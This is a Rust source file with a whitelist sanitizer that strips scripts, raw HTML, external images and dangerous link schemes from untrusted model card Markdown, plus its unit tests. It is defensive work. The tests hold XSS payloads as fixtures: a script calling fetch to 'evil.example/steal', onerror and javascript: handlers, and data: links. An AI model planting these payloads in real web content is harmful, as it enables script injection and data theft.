//! Strict Platform-side whitelist sanitizer for untrusted remote Model Card `README.md` content.
//!
//! Security invariants:
//! - Strips `<script>`, `<style>`, `<iframe>`, `<object>`, `<embed>`, `<svg>` blocks with their bodies.
//! - Strips all remaining raw HTML tags (including `<img onerror=...>`, `<a href="javascript:...">`,
//!   event handler attributes, and HTML comments).
//! - Blocks external Markdown images (`![alt](url)`) by default to prevent leaking Admin IP/Referer
//!   to third-party hosts, replacing them with a safe text notice.
//! - Neutralizes dangerous Markdown link schemes (`javascript:`, `vbscript:`, `data:`, `file:`),
//!   allowing only `https://`, `http://`, and relative/fragment links.

use serde::{Deserialize, Serialize};

/// Sanitized Model Card output returned by [`sanitize_model_card_markdown`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SanitizedModelCard {
    pub markdown: String,
    pub blocked_external_images: usize,
    pub stripped_html_tags: usize,
}

const DANGEROUS_BLOCK_TAGS: &[&str] = &[
    "script", "style", "iframe", "object", "embed", "svg", "noscript", "template",
];

/// Sanitize untrusted third-party Model Card Markdown using a strict whitelist policy.
pub fn sanitize_model_card_markdown(raw: &str) -> SanitizedModelCard {
    let normalized = raw.replace("\r\n", "\n").replace('\r', "\n");
    let mut stripped_html_tags = 0usize;
    let mut blocked_external_images = 0usize;

    // 1. Strip dangerous HTML blocks (tag + inner content) case-insensitively across the entire text.
    let without_blocks = strip_dangerous_html_blocks(&normalized, &mut stripped_html_tags);

    // 2. Strip HTML comments `<!-- ... -->`.
    let without_comments = strip_html_comments(&without_blocks, &mut stripped_html_tags);

    // 3. Process line-by-line while respecting fenced code blocks so code examples remain readable
    //    (dangerous blocks were already stripped above).
    let mut out_lines = Vec::new();
    let mut in_fence = false;
    let mut fence_char = '`';
    let mut fence_len = 0usize;

    for line in without_comments.split('\n') {
        let trimmed = line.trim_start();
        if let Some((ch, len)) = detect_fence(trimmed) {
            if !in_fence {
                in_fence = true;
                fence_char = ch;
                fence_len = len;
                out_lines.push(line.to_owned());
                continue;
            } else if ch == fence_char && len >= fence_len && trimmed[len..].trim().is_empty() {
                in_fence = false;
                out_lines.push(line.to_owned());
                continue;
            }
        }

        if in_fence {
            // Inside fenced code blocks, never interpret Markdown images/links; keep literal text.
            out_lines.push(line.to_owned());
            continue;
        }

        // Strip any remaining raw HTML tags on this line.
        let line_no_html = strip_raw_html_tags(line, &mut stripped_html_tags);

        // Sanitize reference-style link definitions `[id]: url`.
        if let Some(sanitized_ref) = sanitize_reference_definition(&line_no_html) {
            out_lines.push(sanitized_ref);
            continue;
        }

        // Sanitize inline Markdown images and links.
        let sanitized_line = sanitize_markdown_inline(&line_no_html, &mut blocked_external_images);
        out_lines.push(sanitized_line);
    }

    SanitizedModelCard {
        markdown: out_lines.join("\n").trim().to_owned(),
        blocked_external_images,
        stripped_html_tags,
    }
}

fn detect_fence(trimmed: &str) -> Option<(char, usize)> {
    let first = trimmed.chars().next()?;
    if first != '`' && first != '~' {
        return None;
    }
    let count = trimmed.chars().take_while(|&c| c == first).count();
    if count >= 3 {
        Some((first, count))
    } else {
        None
    }
}

fn strip_dangerous_html_blocks(input: &str, stripped_count: &mut usize) -> String {
    let mut current = input.to_owned();
    for tag in DANGEROUS_BLOCK_TAGS {
        let open_needle = format!("<{tag}");
        let close_needle = format!("</{tag}");
        loop {
            let lower = current.to_ascii_lowercase();
            let Some(start) = find_html_tag_start(&lower, &open_needle) else {
                break;
            };
            *stripped_count += 1;
            let after_open = match lower[start..].find('>') {
                Some(rel) => start + rel + 1,
                None => {
                    current.truncate(start);
                    break;
                }
            };
            // Check if self-closing `<iframe ... />`.
            if current[start..after_open].trim_end().ends_with("/>") {
                current.replace_range(start..after_open, "");
                continue;
            }
            if let Some(close_rel) = lower[after_open..].find(&close_needle) {
                let close_start = after_open + close_rel;
                let close_end = match lower[close_start..].find('>') {
                    Some(rel) => close_start + rel + 1,
                    None => current.len(),
                };
                current.replace_range(start..close_end, "");
            } else {
                // Unclosed dangerous block: remove from opening tag to end of input.
                current.truncate(start);
                break;
            }
        }
    }
    current
}

fn find_html_tag_start(lower: &str, open_needle: &str) -> Option<usize> {
    let mut offset = 0usize;
    while let Some(rel) = lower[offset..].find(open_needle) {
        let idx = offset + rel;
        let next_idx = idx + open_needle.len();
        let valid_boundary = lower
            .as_bytes()
            .get(next_idx)
            .is_none_or(|b| matches!(b, b'>' | b'/' | b' ' | b'\t' | b'\n' | b'\r'));
        if valid_boundary {
            return Some(idx);
        }
        offset = next_idx;
    }
    None
}

fn strip_html_comments(input: &str, stripped_count: &mut usize) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find("<!--") {
        out.push_str(&rest[..start]);
        *stripped_count += 1;
        let after = &rest[start + 4..];
        if let Some(end) = after.find("-->") {
            rest = &after[end + 3..];
        } else {
            return out;
        }
    }
    out.push_str(rest);
    out
}

fn strip_raw_html_tags(line: &str, stripped_count: &mut usize) -> String {
    let mut out = String::with_capacity(line.len());
    let bytes = line.as_bytes();
    let mut i = 0usize;
    let mut in_inline_code = false;

    while i < bytes.len() {
        if bytes[i] == b'`' {
            in_inline_code = !in_inline_code;
            out.push('`');
            i += 1;
            continue;
        }
        if !in_inline_code && bytes[i] == b'<' {
            // Check if this looks like an HTML tag: `</tag`, `<tag`, or `<!...`
            let next = bytes.get(i + 1).copied();
            let looks_like_tag =
                matches!(next, Some(b'a'..=b'z' | b'A'..=b'Z' | b'/' | b'!' | b'?'));
            if looks_like_tag {
                if let Some(end_rel) = find_tag_close(&line[i + 1..]) {
                    *stripped_count += 1;
                    i = i + 1 + end_rel + 1;
                    continue;
                }
            }
        }
        let ch = line[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn find_tag_close(s: &str) -> Option<usize> {
    let mut in_single = false;
    let mut in_double = false;
    for (idx, ch) in s.char_indices() {
        match ch {
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            '>' if !in_single && !in_double => return Some(idx),
            _ => {}
        }
    }
    None
}

fn sanitize_reference_definition(line: &str) -> Option<String> {
    let trimmed = line.trim_start();
    if !trimmed.starts_with('[') {
        return None;
    }
    let close_bracket = trimmed.find("]:")?;
    let label = &trimmed[1..close_bracket];
    if label.is_empty() || label.contains('[') || label.contains(']') {
        return None;
    }
    let target = trimmed[close_bracket + 2..].trim();
    let url = target
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .trim_matches(|c| c == '<' || c == '>');
    if is_safe_markdown_link_url(url) {
        Some(line.to_owned())
    } else {
        Some(String::new())
    }
}

fn sanitize_markdown_inline(line: &str, blocked_external_images: &mut usize) -> String {
    let mut out = String::with_capacity(line.len());
    let bytes = line.as_bytes();
    let mut i = 0usize;
    let mut in_inline_code = false;

    while i < bytes.len() {
        if bytes[i] == b'`' {
            in_inline_code = !in_inline_code;
            out.push('`');
            i += 1;
            continue;
        }

        if !in_inline_code {
            // Markdown image: `![alt](url ...)`
            if bytes[i] == b'!' && bytes.get(i + 1) == Some(&b'[') {
                if let Some((alt, _url, end_idx)) = parse_md_bracket_paren(line, i + 1) {
                    *blocked_external_images += 1;
                    let clean_alt = alt.trim();
                    if clean_alt.is_empty() {
                        out.push_str("[External image blocked]");
                    } else {
                        out.push_str(&format!("[External image blocked: {clean_alt}]"));
                    }
                    i = end_idx;
                    continue;
                }
            }

            // Markdown link: `[text](url ...)`
            if bytes[i] == b'[' {
                if let Some((text, url, end_idx)) = parse_md_bracket_paren(line, i) {
                    // Recursively sanitize inner text (e.g. linked badge image `[![alt](img)](href)`).
                    let inner = sanitize_markdown_inline(text, blocked_external_images);
                    if is_safe_markdown_link_url(url) {
                        out.push('[');
                        out.push_str(&inner);
                        out.push_str("](");
                        out.push_str(url.trim());
                        out.push(')');
                    } else {
                        out.push_str(&inner);
                    }
                    i = end_idx;
                    continue;
                }
            }
        }

        let ch = line[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Parse `[text](target)` starting at `open_bracket_idx`, supporting one level of nested brackets
/// (such as `[![badge](https://...)](https://...)`).
fn parse_md_bracket_paren(s: &str, open_bracket_idx: usize) -> Option<(&str, &str, usize)> {
    let bytes = s.as_bytes();
    if bytes.get(open_bracket_idx) != Some(&b'[') {
        return None;
    }
    let mut depth = 0usize;
    let mut close_bracket = None;
    let mut i = open_bracket_idx;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' => {
                i += 2;
                continue;
            }
            b'[' => depth += 1,
            b']' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    close_bracket = Some(i);
                    break;
                }
            }
            _ => {}
        }
        i += 1;
    }
    let close_bracket = close_bracket?;
    if bytes.get(close_bracket + 1) != Some(&b'(') {
        return None;
    }
    let mut paren_depth = 0usize;
    let mut close_paren = None;
    let mut j = close_bracket + 1;
    while j < bytes.len() {
        match bytes[j] {
            b'\\' => {
                j += 2;
                continue;
            }
            b'(' => paren_depth += 1,
            b')' => {
                paren_depth = paren_depth.saturating_sub(1);
                if paren_depth == 0 {
                    close_paren = Some(j);
                    break;
                }
            }
            _ => {}
        }
        j += 1;
    }
    let close_paren = close_paren?;
    let text = &s[open_bracket_idx + 1..close_bracket];
    let raw_target = s[close_bracket + 2..close_paren].trim();
    // Strip optional Markdown link title: `(https://example.com "title")`.
    let url = raw_target
        .split_whitespace()
        .next()
        .unwrap_or_default()
        .trim_matches(|c| c == '<' || c == '>');
    Some((text, url, close_paren + 1))
}

/// Whitelist check for Markdown link URLs: only `https://`, `http://`, or fragment/relative paths.
pub fn is_safe_markdown_link_url(raw_url: &str) -> bool {
    // Strip ASCII control characters and whitespace to defeat obfuscated schemes like `java\tscript:`.
    let cleaned: String = raw_url
        .chars()
        .filter(|c| !c.is_ascii_control() && !c.is_whitespace())
        .collect();
    if cleaned.is_empty() {
        return false;
    }
    let lower = cleaned.to_ascii_lowercase();
    // Block HTML entity obfuscation of scheme characters.
    if lower.contains("&#") && lower.contains(':') {
        return false;
    }
    if lower.starts_with("https://") || lower.starts_with("http://") || lower.starts_with('#') {
        return true;
    }
    // Reject protocol-relative `//evil.example` and any explicit unknown/dangerous scheme `foo:`.
    if lower.starts_with("//") {
        return false;
    }
    // Allow relative paths that do not contain a scheme colon before the first `/`.
    let first_slash = lower.find('/').unwrap_or(lower.len());
    !lower[..first_slash].contains(':')
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn strips_scripts_iframes_raw_html_and_event_handlers() {
        let raw = r#"
# Kokoro TTS

<script>alert('xss')</script>
<SCRIPT type="text/javascript">fetch('https://evil.example/steal')</SCRIPT>
<iframe src="https://evil.example/frame"></iframe>
<img src="x" onerror="alert(1)" />
<div onclick="steal()">Safe text inside div</div>
<!-- hidden comment -->
<a href="javascript:alert(2)">Bad HTML link</a>

Safe paragraph with **bold** and [docs](https://huggingface.co/audio-cpp/audio.cpp-gguf).
"#;

        let sanitized = sanitize_model_card_markdown(raw);
        assert!(!sanitized.markdown.contains("<script"));
        assert!(!sanitized.markdown.contains("alert("));
        assert!(!sanitized.markdown.contains("<iframe"));
        assert!(!sanitized.markdown.contains("<img"));
        assert!(!sanitized.markdown.contains("onerror"));
        assert!(!sanitized.markdown.contains("onclick"));
        assert!(!sanitized.markdown.contains("<div"));
        assert!(!sanitized.markdown.contains("javascript:"));
        assert!(!sanitized.markdown.contains("hidden comment"));
        assert!(sanitized.markdown.contains("# Kokoro TTS"));
        assert!(sanitized.markdown.contains("Safe text inside div"));
        assert!(
            sanitized
                .markdown
                .contains("[docs](https://huggingface.co/audio-cpp/audio.cpp-gguf)")
        );
        assert!(sanitized.stripped_html_tags >= 6);
    }

    #[test]
    fn blocks_external_markdown_images_and_dangerous_link_schemes() {
        let raw = r#"
![tracker](https://evil.example/track.png)
![](https://evil.example/pixel.gif)
[![build badge](https://img.shields.io/badge.svg)](https://github.com/0xShug0/audio.cpp)
[click me](javascript:alert(1))
[obfuscated](java	script:alert(2))
[data link](data:text/html,<script>alert(3)</script>)
[anchor](#usage)
[ref-bad]: javascript:void(0)
[ref-ok]: https://example.com/license
"#;

        let sanitized = sanitize_model_card_markdown(raw);
        assert_eq!(sanitized.blocked_external_images, 3);
        assert!(
            !sanitized
                .markdown
                .contains("https://evil.example/track.png")
        );
        assert!(
            !sanitized
                .markdown
                .contains("https://evil.example/pixel.gif")
        );
        assert!(!sanitized.markdown.contains("img.shields.io"));
        assert!(
            sanitized
                .markdown
                .contains("[External image blocked: tracker]")
        );
        assert!(sanitized.markdown.contains("[External image blocked]"));
        assert!(sanitized.markdown.contains(
            "[[External image blocked: build badge]](https://github.com/0xShug0/audio.cpp)"
        ));
        assert!(!sanitized.markdown.contains("javascript:"));
        assert!(!sanitized.markdown.contains("data:text/html"));
        assert!(sanitized.markdown.contains("click me"));
        assert!(sanitized.markdown.contains("[anchor](#usage)"));
        assert!(!sanitized.markdown.contains("[ref-bad]"));
        assert!(
            sanitized
                .markdown
                .contains("[ref-ok]: https://example.com/license")
        );
    }
}
